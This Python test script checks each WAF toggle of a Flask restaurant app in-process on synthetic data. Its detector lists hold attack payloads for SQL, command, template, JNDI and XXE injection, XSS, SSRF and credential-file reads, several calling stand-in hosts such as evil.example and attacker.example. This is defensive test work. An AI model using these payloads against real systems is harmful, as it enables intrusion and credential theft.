"""Check every WAF settings toggle against the real protected Flask stack.

For each protection the script sends attack and normal requests three times:
toggle ON (Block mode), toggle OFF, and toggle ON in Monitor mode. Toggles are
changed through the real operator login + /waf-api/settings API (CSRF included),
exactly like the /settings page does. Everything runs in-process on temporary
synthetic databases; nothing is sent over the network.

Run:  .venv\\Scripts\\python.exe -m waf.scripts.protection_matrix
Writes security/reports/protection-matrix.json
"""
import itertools
import json
import os
import re
import statistics
import tempfile
import time
from pathlib import Path

from werkzeug.security import generate_password_hash
from werkzeug.test import Client
from werkzeug.wrappers import Response

ROOT = Path(__file__).resolve().parents[2]
OUT = ROOT / 'security' / 'reports' / 'protection-matrix.json'
MGMT = 'https://staging.test'

_ips = (f'10.{a}.{b}.{c}' for a, b, c in itertools.product(range(1, 250), range(256), range(1, 255)))


def fresh_ip():
    return next(_ips)


class FullClient(Client):
    # Always read the whole WSGI response, as a real server does. A partially
    # consumed a2wsgi response never finishes its ASGI task, so its capacity
    # lease would only expire after the TTL and distort the measurements.
    def open(self, *args, **kwargs):
        kwargs.setdefault('buffered', True)
        return super().open(*args, **kwargs)


class Stack:
    def __init__(self, root: Path, allow_disabled_mode=True):
        from backend.server import create_app, get_db_connection
        from waf.config import WAFSettings
        from waf.wsgi import protect_wsgi
        self.restaurant = create_app({
            'TESTING': False, 'SECRET_KEY': 'synthetic-flask-secret-at-least-32-characters',
            'DATABASE_URL': None, 'DATABASE_PATH': str(root / 'restaurant.sqlite3'),
            'CORS_ALLOWED_ORIGINS': ['https://chillibek.online'], 'RATELIMIT_STORAGE_URI': 'memory://',
        })
        with self.restaurant.app_context(), get_db_connection() as connection:
            connection.execute('INSERT INTO staff(username,password,role) VALUES (?,?,?)',
                               ('synthetic-admin', generate_password_hash('synthetic-staff-password'), 'admin'))
        self.settings = WAFSettings(
            policy_path=root / 'policy.sqlite3', log_path=root / 'events.log',
            allow_disabled_mode=allow_disabled_mode,
            dashboard_username='waf-operator',
            dashboard_password_hash=generate_password_hash('synthetic-waf-password'),
            dashboard_session_secret='synthetic-waf-session-secret-at-least-32-characters',
        )
        self.wrapper = protect_wsgi(self.restaurant, self.settings)
        self.client = FullClient(self.wrapper, Response)
        self.operator = FullClient(self.wrapper, Response)
        page = self.operator.get('/dashboard/login?next=/settings', base_url=MGMT)
        token = re.search(r'name="csrf_token" value="([^"]+)"', page.text)[1]
        login = self.operator.post('/dashboard/login', base_url=MGMT, data={
            'username': 'waf-operator', 'password': 'synthetic-waf-password', 'csrf_token': token, 'next': '/settings'})
        assert login.status_code == 303, login.status_code
        self.defaults = self.read()['policy']

    def read(self):
        result = self.operator.get('/waf-api/settings', base_url=MGMT)
        assert result.status_code == 200, result.text
        return result.json

    def set(self, **changes):
        before = self.read()
        policy = {**self.defaults, **changes}
        result = self.operator.put('/waf-api/settings', base_url=MGMT, headers={'X-CSRF-Token': before['csrf_token']},
                                   json={'revision': before['revision'], 'policy': policy})
        return result

    def log_lines(self):
        path = self.settings.log_path
        return path.read_text(encoding='utf-8').splitlines() if path.exists() else []

    def request(self, method, path, ip=None, **kwargs):
        before = len(self.log_lines())
        response = self.client.open(path, method=method,
                                    environ_overrides={'REMOTE_ADDR': ip or fresh_ip()}, **kwargs)
        new = self.log_lines()[before:]
        rules = sorted({r for line in new for r in json.loads(line)['matched_rules']})
        decision = json.loads(new[-1])['decision'] if new else None
        return {'status': response.status_code, 'rules': rules, 'decision': decision, 'logged': bool(new)}

    def close(self):
        self.wrapper.close()
        self.restaurant.config['DB_ENGINE'].dispose()


def blocked(result):
    # 400 counts only when the WAF itself refused (e.g. the always-on HTTP protocol guard).
    return (result['status'] in (403, 413, 429) and result['decision'] in ('blocked', None)
            or result['status'] == 400 and result['decision'] == 'blocked')


def order_body(value):
    return {'table_number': '1', 'items': [{'id': 1, 'qty': 1, 'name': value[:120]}]}


DETECTORS = {
    'sql_injection': {
        'title': 'SQL Injection Protection', 'rule': 'SQLI-001',
        'attacks': ["' OR 1=1 --", "1 UNION SELECT username,password FROM staff", "1; DROP TABLE orders",
                    "1' AND SLEEP(5)--", "'||'1'='1", "1 UN/**/ION SEL/**/ECT password FROM staff",
                    "%2527%2520OR%25201%253D1--", "1' AND extractvalue(1,concat(0x7e,version()))--"],
        'benign': ['Борщ с говядиной', 'salad and soup', "O'Brien", 'select a table near window'],
    },
    'xss': {
        'title': 'XSS Protection', 'rule': 'XSS-001',
        'attacks': ['<script>alert(1)</script>', '<img src=x onerror=alert(1)>', '<svg onload=alert(1)>',
                    'javascript:alert(document.cookie)', '%3Cscript%3Ealert(1)%3C%2Fscript%3E',
                    '&lt;script&gt;alert(1)&lt;/script&gt;', '<iframe srcdoc="<script>alert(1)</script>">',
                    '<a href="jav&#x09;ascript:alert(1)">x</a>'],
        'benign': ['5 < 6 and 7 > 3', 'Tom & Jerry', '<b>bold</b> pizza', 'online order'],
    },
    'path_traversal': {
        'title': 'Path Traversal Protection', 'rule': 'TRAV-001',
        'attacks': ['../../etc/passwd', '..%2f..%2f..%2fetc%2fpasswd', '%252e%252e%252f%252e%252e%252fetc/shadow',
                    '..\\..\\windows\\win.ini', '/.env', '/.git/config', '/proc/self/environ', 'C:/Windows/System32'],
        'benign': ['menu/soups/../salads', '1.5 kg', 'version 2.0..3.0', 'images/pizza.png'],
    },
    'command_injection': {
        'title': 'Command Injection Protection', 'rule': 'CMD-001',
        'attacks': ['; whoami', '| whoami', '$(curl http://evil.example/x)', '`id`', '&& ping -c 1 10.0.0.1',
                    '|| uname -a', '; rm -rf /tmp/x', '; python3 -c 1'],
        'benign': ['fish & chips', 'cat food; dog food', 'salt | pepper', 'ping pong table'],
    },
    'blind_sql_injection': {
        'title': 'Blind SQL Injection Protection', 'rule': 'BSQLI-001',
        'attacks': ["1 AND ASCII(SUBSTRING(version(),1,1))>52", "1; WAITFOR DELAY '0:0:5'--", "1 AND 1=2--",
                    "1' AND IF(1=1,SLEEP(5),0)--", "1 AND SL/**/EEP(5)", "1' AND '1'='2",
                    "1; EXEC master..xp_dirtree '\\\\attacker.example\\x'--", "1 AND UTL_HTTP.REQUEST('http://attacker.example')=1"],
        'benign': ['Sleep well after dinner', 'mid-size pizza', 'length 30 cm', 'case of water'],
    },
    'ssrf': {
        'title': 'SSRF & Cloud Metadata Protection', 'rule': 'SSRF-001',
        'attacks': ['http://169.254.169.254/latest/meta-data/iam/security-credentials/',
                    'http://metadata.google.internal/computeMetadata/v1/', 'http://2852039166/', 'http://0xa9fea9fe/',
                    'http://[::ffff:169.254.169.254]/', 'gopher://127.0.0.1:6379/_FLUSHALL',
                    'http://169.254.169.254.nip.io/', 'http://100.100.100.200/latest/meta-data/'],
        'benign': ['https://images.unsplash.com/photo-1.jpg', 'https://chillibek.online/', '0.5', '10.5'],
    },
    'cloud_credentials': {
        'title': 'Cloud Credential File Protection', 'rule': 'CLOUD-001',
        'attacks': ['/home/ubuntu/.aws/credentials', '/root/.kube/config', '/var/run/secrets/kubernetes.io/serviceaccount/token',
                    '/var/run/docker.sock', '~/.config/gcloud/application_default_credentials.json',
                    'terraform.tfstate', '${env:AWS_SECRET_ACCESS_KEY}', '~/.docker/config.json'],
        'benign': ['Kubernetes course', 'aws lambda', 'docker image of pizza', 'credentials please'],
    },
    'xxe': {
        'title': 'XXE Protection', 'rule': 'XXE-001',
        'attacks': ['<!DOCTYPE f [<!ENTITY x SYSTEM "file:///etc/passwd">]><f>&x;</f>',
                    '<!DOCTYPE f [<!ENTITY % x SYSTEM "http://attacker.example/e.dtd"> %x;]>',
                    '<!DOCTYPE l [<!ENTITY a "a"><!ENTITY b "&a;&a;&a;">]><l>&b;</l>',
                    '<f xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="file:///etc/hosts"/></f>',
                    '<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://attacker.example/e.dtd">'],
        'benign': ['<?xml version="1.0"?><order><item>Plov</item></order>', '<!DOCTYPE html>', 'XML course', 'entity'],
    },
    'ssti': {
        'title': 'Template Injection Protection', 'rule': 'SSTI-001',
        'attacks': ['{{7*7}}', '{{config.items()}}', "{{''.__class__.__mro__[1].__subclasses__()}}", '{% import os %}',
                    '${7*7}', '<%= 7*7 %>', "${T(java.lang.Runtime).getRuntime().exec('id')}", '#set($x=1)'],
        'benign': ['{{name}}', 'Price {total}', '50% off', 'C# {get; set;}'],
    },
    'jndi_injection': {
        'title': 'Log4Shell / JNDI Protection', 'rule': 'JNDI-001',
        'attacks': ['${jndi:ldap://attacker.example/a}', '${${lower:j}ndi:ldap://attacker.example/a}',
                    '${${::-j}${::-n}${::-d}${::-i}:rmi://attacker.example/a}', '${jndi:dns://attacker.example/a}',
                    '${${upper:j}ndi:ldaps://attacker.example/a}', '${j${k8s:k5:-ND}i:ldap://attacker.example/a}'],
        'benign': ['${price}', '$5 total', 'Java course', 'JNDI tutorial'],
    },
    'nosql_injection': {
        'title': 'NoSQL Injection Protection', 'rule': 'NOSQL-001',
        'attacks': ['$ne', 'username[$ne]=admin', '{"$where": "this.password.length > 0"}', '{"$regex": "^adm"}',
                    "';return true;var x='", '{"password": {"$gt": ""}}', 'db.users.find()'],
        'benign': ['$5 menu', 'Price in $', 'return policy', 'this is good'],
    },
}


def run_detector(stack, category, spec):
    rows = []
    vectors = [
        ('query', lambda v, ip: stack.request('GET', '/api/menu', ip, query_string={'q': v})),
        ('json-body', lambda v, ip: stack.request('POST', '/api/orders', ip, json=order_body(v))),
    ]
    for state, changes in [('on', {}), ('off', {category: False}), ('monitor', {'mode': 'monitor'})]:
        assert stack.set(**changes).status_code == 200
        for kind in ('attacks', 'benign'):
            for value in spec[kind]:
                for vector, send in vectors:
                    result = send(value, fresh_ip())
                    rows.append({'state': state, 'kind': kind[:-1] if kind == 'attacks' else 'benign',
                                 'payload': value, 'vector': vector, **result})
    stack.set()
    return summarize(spec['title'], category, spec['rule'], rows)


def summarize(title, key, rule, rows):
    def pick(state, kind):
        return [r for r in rows if r['state'] == state and r['kind'] == kind]
    on_att, off_att, mon_att = pick('on', 'attack'), pick('off', 'attack'), pick('monitor', 'attack')
    on_ben = pick('on', 'benign')
    return {
        'key': key, 'title': title, 'rule': rule,
        'attacks_total': len(on_att),
        'blocked_on': sum(blocked(r) for r in on_att),
        'passed_off': sum(not blocked(r) for r in off_att),
        'monitor_passed_and_logged': sum((not blocked(r)) and rule in r['rules'] for r in mon_att),
        'benign_total': len(on_ben),
        'false_positives_on': sum(blocked(r) for r in on_ben),
        'missed': sorted({f"{r['payload']} [{r['vector']}]" for r in on_att if not blocked(r)}),
        # With this toggle OFF, an attack may still be stopped by an overlapping
        # detector (defence in depth, e.g. SLEEP() is both SQLi and blind SQLi).
        'caught_by_others_off': sorted({rule for r in off_att if blocked(r) for rule in r['rules']}),
        'false_positive_payloads': sorted({f"{r['payload']} [{r['vector']}]" for r in on_ben if blocked(r)}),
        'rows': rows,
    }


def run_headers(stack):
    attacks = [('X-HTTP-Method-Override', 'DELETE'), ('X-Method-Override', 'PUT'), ('X-HTTP-Method', 'DELETE'),
               ('X-Note', 'ok\x01injected')]
    benign = [('User-Agent', 'Mozilla/5.0 (Windows NT 10.0)'), ('Accept-Language', 'ru-RU,ru;q=0.9'),
              ('Referer', 'https://chillibek.online/')]
    rows = []
    for state, changes in [('on', {}), ('off', {'suspicious_headers': False}), ('monitor', {'mode': 'monitor'})]:
        assert stack.set(**changes).status_code == 200
        for kind, items in (('attack', attacks), ('benign', benign)):
            for name, value in items:
                try:
                    result = stack.request('GET', '/api/menu', headers={name: value})
                except Exception as error:  # werkzeug may refuse control characters itself
                    result = {'status': None, 'rules': [], 'decision': f'client refused: {type(error).__name__}', 'logged': False}
                rows.append({'state': state, 'kind': kind, 'payload': f'{name}: {value!r}', 'vector': 'header', **result})
    stack.set()
    return summarize('Suspicious Header Detection', 'suspicious_headers', 'HEADER-001', rows)


def burst(stack, path, count, ip, method='GET'):
    return [stack.request(method, path, ip)['status'] for _ in range(count)]


def first_index(statuses, code):
    return next((i + 1 for i, s in enumerate(statuses) if s == code), None)


def run_rate(stack):
    out = {'key': 'rate_limiting', 'title': 'Global and Route Rate Limiting', 'rule': 'RATE-001'}
    stack.set()
    route = burst(stack, '/api/menu', 100, fresh_ip())
    out['on_route_100_requests'] = {'ok': route.count(200), 'limited_429': route.count(429), 'first_429_at': first_index(route, 429)}
    ip = fresh_ip()
    mixed = []
    for i in range(130):
        mixed.append(stack.request('GET', '/api/menu' if i % 2 else '/api/orders', ip)['status'])
    out['on_global_130_mixed'] = {'limited_429': mixed.count(429), 'first_429_at': first_index(mixed, 429)}
    other = stack.request('GET', '/api/menu', fresh_ip())['status']
    out['other_client_after_limit'] = other
    stack.set(rate_limiting=False)
    off = burst(stack, '/api/menu', 100, fresh_ip())
    out['off_route_100_requests'] = {'ok': off.count(200), 'limited_429': off.count(429)}
    stack.set(mode='monitor')
    mon_ip = fresh_ip()
    mon = [stack.request('GET', '/api/menu', mon_ip) for _ in range(100)]
    out['monitor_100_requests'] = {'ok': sum(r['status'] == 200 for r in mon),
                                   'logged_rate_events': sum('RATE-001' in r['rules'] for r in mon)}
    stack.set(rate_limit_requests=20, route_limit_requests=10)
    custom = burst(stack, '/api/menu', 15, fresh_ip())
    out['custom_limit_10_per_route'] = {'first_429_at': first_index(custom, 429)}
    stack.set()
    out['works'] = (out['on_route_100_requests']['first_429_at'] == 91 and out['off_route_100_requests']['limited_429'] == 0
                    and other == 200 and out['custom_limit_10_per_route']['first_429_at'] == 11)
    return out


def run_size(stack):
    out = {'key': 'request_size', 'title': 'Request Size Protection', 'rule': 'SIZE-001'}
    big = b'{"table_number":"1","items":[{"id":1,"qty":1}],"pad":"' + b'A' * (1_100_000) + b'"}'
    small = json.dumps(order_body('Plov')).encode()
    send = lambda body: stack.request('POST', '/api/orders', data=body, content_type='application/json')
    stack.set()
    out['on_1_1mb'] = send(big)
    out['on_small'] = send(small)
    stack.set(request_size_bytes=2048)
    out['on_limit_2kb_send_4kb'] = send(b'{"pad":"' + b'A' * 4096 + b'"}')
    out['on_limit_2kb_send_small'] = send(small)
    stack.set(request_size=False)
    out['off_1_1mb'] = send(big)
    stack.set(mode='monitor', request_size_bytes=2048)
    out['monitor_4kb'] = send(b'{"pad":"' + b'A' * 4096 + b'"}')
    stack.set()
    out['works'] = (out['on_1_1mb']['status'] == 413 and out['on_limit_2kb_send_4kb']['status'] == 413
                    and out['on_small']['status'] != 413 and out['off_1_1mb']['decision'] != 'blocked')
    return out


def run_login(stack, prod_stack):
    out = {'key': 'brute_force', 'title': 'Login Abuse Protection', 'rule': 'AUTH-001'}
    wrong = {'username': 'synthetic-admin', 'password': 'wrong-password'}
    good = {'username': 'synthetic-admin', 'password': 'synthetic-staff-password'}
    login = lambda body, ip: stack.request('POST', '/api/staff/login', ip, json=body)
    stack.set()
    ip = fresh_ip()
    seq = [login(wrong, ip)['status'] for _ in range(6)]
    out['on_6_wrong_same_account'] = seq
    out['on_correct_password_while_locked'] = login(good, fresh_ip())['status']
    ip2 = fresh_ip()
    per_ip = [login({'username': f'nobody-{i}', 'password': 'x'}, ip2)['status'] for i in range(22)]
    out['on_22_wrong_different_accounts_one_ip'] = {'first_429_at': first_index(per_ip, 429), 'statuses': per_ip}
    stack.set(brute_force=False, login_max_attempts=5)
    ip3 = fresh_ip()
    out['off_staging_8_wrong'] = [stack.request('POST', '/api/staff/login', ip3,
                                                json={'username': 'other-user', 'password': 'x'})['status'] for _ in range(8)]
    stack.set()
    # Production configuration: allow_disabled_mode=False, exactly like PythonAnywhere.
    prod = prod_stack
    out['production_try_disable'] = prod.set(brute_force=False).status_code
    out['production_menu_after_disable_attempt'] = prod.request('GET', '/api/menu')['status']
    prod.set()
    prod.set(mode='monitor')
    ip4 = fresh_ip()
    out['production_monitor_mode_6_wrong'] = [prod.request('POST', '/api/staff/login', ip4, json=wrong)['status'] for _ in range(6)]
    prod.set()
    out['works'] = seq[:5] == [401] * 5 and seq[5] == 429 and out['on_22_wrong_different_accounts_one_ip']['first_429_at'] is not None
    return out


def run_bot(stack):
    out = {'key': 'bot_detection', 'title': 'Scanner Behavior Protection', 'rule': 'BOT-001'}
    paths = ['/admin', '/wp-login.php', '/phpmyadmin', '/backup.zip', '/config.php', '/api/v1', '/server-status',
             '/old', '/test', '/db.sql', '/login.php', '/console', '/api/debug', '/actuator', '/cgi-bin/x']
    def scan(ip):
        return [stack.request('GET', p, ip)['status'] for p in paths]
    stack.set()
    ip = fresh_ip()
    on = scan(ip)
    out['on_15_unknown_paths'] = on
    out['on_real_page_after_scan_same_ip'] = stack.request('GET', '/api/menu', ip)['status']
    out['on_other_client'] = stack.request('GET', '/api/menu', fresh_ip())['status']
    stack.set(bot_detection=False)
    out['off_15_unknown_paths'] = scan(fresh_ip())
    stack.set()
    out['works'] = 429 in on and 429 not in out['off_15_unknown_paths'] and out['on_other_client'] == 200
    return out


def run_leak(stack):
    from backend.server import get_db_connection
    out = {'key': 'credential_leak', 'title': 'Credential Leak Prevention', 'rule': 'LEAK-001'}
    with stack.restaurant.app_context(), get_db_connection() as connection:
        connection.execute('INSERT INTO menu_items(category,name,description,weight,price,image_url) VALUES (?,?,?,?,?,?)',
                           ('snacks', 'Leaky item', 'misconfigured note: AKIAIOSFODNN7EXAMPLE', '1 pc', 100, ''))
    stack.set()
    out['on'] = stack.request('GET', '/api/menu')
    stack.set(credential_leak=False)
    out['off'] = stack.request('GET', '/api/menu')
    stack.set(mode='monitor')
    out['monitor'] = stack.request('GET', '/api/menu')
    with stack.restaurant.app_context(), get_db_connection() as connection:
        connection.execute("DELETE FROM menu_items WHERE name='Leaky item'")
    stack.set()
    out['on_clean_menu'] = stack.request('GET', '/api/menu')
    out['works'] = (out['on']['status'] == 502 and 'LEAK-001' in out['on']['rules'] and out['off']['status'] == 200
                    and out['monitor']['status'] == 200 and 'LEAK-001' in out['monitor']['rules']
                    and out['on_clean_menu']['status'] == 200)
    return out


def run_logging(stack):
    out = {'key': 'event_logging', 'title': 'Security Event Logging', 'rule': '-'}
    stack.set()
    out['on_attack_logged'] = stack.request('GET', '/api/menu', query_string={'q': "' OR 1=1--"})['logged']
    stack.set(event_logging=False)
    off = stack.request('GET', '/api/menu', query_string={'q': "' OR 1=1--"})
    out['off_attack_status'] = off['status']
    out['off_attack_logged'] = off['logged']
    with __import__('sqlite3').connect(stack.settings.policy_path) as db:
        out['audit_rows_still_recorded'] = db.execute('SELECT COUNT(*) FROM configuration_audit').fetchone()[0]
    stack.set()
    out['works'] = out['on_attack_logged'] and not out['off_attack_logged'] and off['status'] == 403
    return out


def run_csp(stack):
    out = {'key': 'csp', 'title': 'Content Security Policy', 'rule': '-'}
    get = lambda: stack.operator.get('/settings/', base_url=MGMT).headers
    stack.set()
    headers = get()
    out['on_header'] = headers.get('Content-Security-Policy', '')
    stack.set(csp={**stack.defaults['csp'], 'mode': 'report-only'})
    out['report_only_header_present'] = 'Content-Security-Policy-Report-Only' in get()
    stack.set(csp={**stack.defaults['csp'], 'mode': 'off'})
    h = get()
    out['off_header_present'] = 'Content-Security-Policy' in h or 'Content-Security-Policy-Report-Only' in h
    stack.set()
    out['works'] = "script-src 'self'" in out['on_header'] and out['report_only_header_present'] and not out['off_header_present']
    return out


def run_modes(stack):
    out = {'key': 'mode', 'title': 'Enforcement Mode (Block / Monitor / Disabled)', 'rule': '-'}
    probe = lambda: stack.request('GET', '/api/menu', query_string={'q': '<script>alert(1)</script>'})
    for mode in ('block', 'monitor', 'disabled'):
        stack.set(mode=mode)
        out[mode] = probe()
    stack.set()
    out['works'] = (out['block']['status'] == 403 and out['monitor']['status'] == 200 and 'XSS-001' in out['monitor']['rules']
                    and out['disabled']['status'] == 200)
    return out


def run_latency(stack):
    def measure(n=150):
        times = []
        for _ in range(n):
            start = time.perf_counter()
            stack.request('GET', '/api/menu')
            times.append((time.perf_counter() - start) * 1000)
        return round(statistics.median(times), 2), round(sorted(times)[int(n * 0.95)], 2)
    stack.set()
    on = measure()
    stack.set(mode='disabled')
    off = measure()
    stack.set()
    return {'all_on_median_ms': on[0], 'all_on_p95_ms': on[1], 'disabled_median_ms': off[0], 'disabled_p95_ms': off[1]}


def main():
    with tempfile.TemporaryDirectory(prefix='chillibek-matrix-') as directory:
        root = Path(directory)
        os.environ['FLASK_SECRET_KEY'] = 'synthetic-flask-secret-at-least-32-characters'
        os.environ['DATABASE_PATH'] = str(root / 'import.sqlite3')
        os.environ['DATABASE_URL'] = ''
        os.environ['WAF_POLICY_PATH'] = str(root / 'policy.sqlite3')
        from backend.server import app as import_only_app
        import_only_app.config['DB_ENGINE'].dispose()
        (root / 'staging').mkdir()
        (root / 'production').mkdir()
        stack = Stack(root / 'staging', allow_disabled_mode=True)
        prod = Stack(root / 'production', allow_disabled_mode=False)
        results = {'generated_at': time.strftime('%Y-%m-%d %H:%M:%S'), 'protections': []}
        try:
            for category, spec in DETECTORS.items():
                print('…', spec['title'], flush=True)
                results['protections'].append(run_detector(stack, category, spec))
            for fn in (run_headers, run_rate, run_size, run_bot, run_leak, run_logging, run_csp, run_modes):
                print('…', fn.__name__, flush=True)
                results['protections'].append(fn(stack))
            print('… run_login', flush=True)
            results['protections'].append(run_login(stack, prod))
            print('… latency', flush=True)
            results['latency'] = run_latency(stack)
        finally:
            stack.close()
            prod.close()
    OUT.parent.mkdir(parents=True, exist_ok=True)
    OUT.write_text(json.dumps(results, ensure_ascii=False, indent=1), encoding='utf-8')
    for p in results['protections']:
        if 'attacks_total' in p:
            print(f"{p['title']:32} blocked {p['blocked_on']}/{p['attacks_total']}  OFF passed {p['passed_off']}/{p['attacks_total']}"
                  f"  monitor logged {p['monitor_passed_and_logged']}  FP {p['false_positives_on']}/{p['benign_total']}"
                  f"  missed={p['missed']} fp={p['false_positive_payloads']} others_off={p['caught_by_others_off']}")
        else:
            print(f"{p['title']:32} works={p.get('works')}")
    print('latency', results['latency'])
    print('wrote', OUT)


if __name__ == '__main__':
    main()
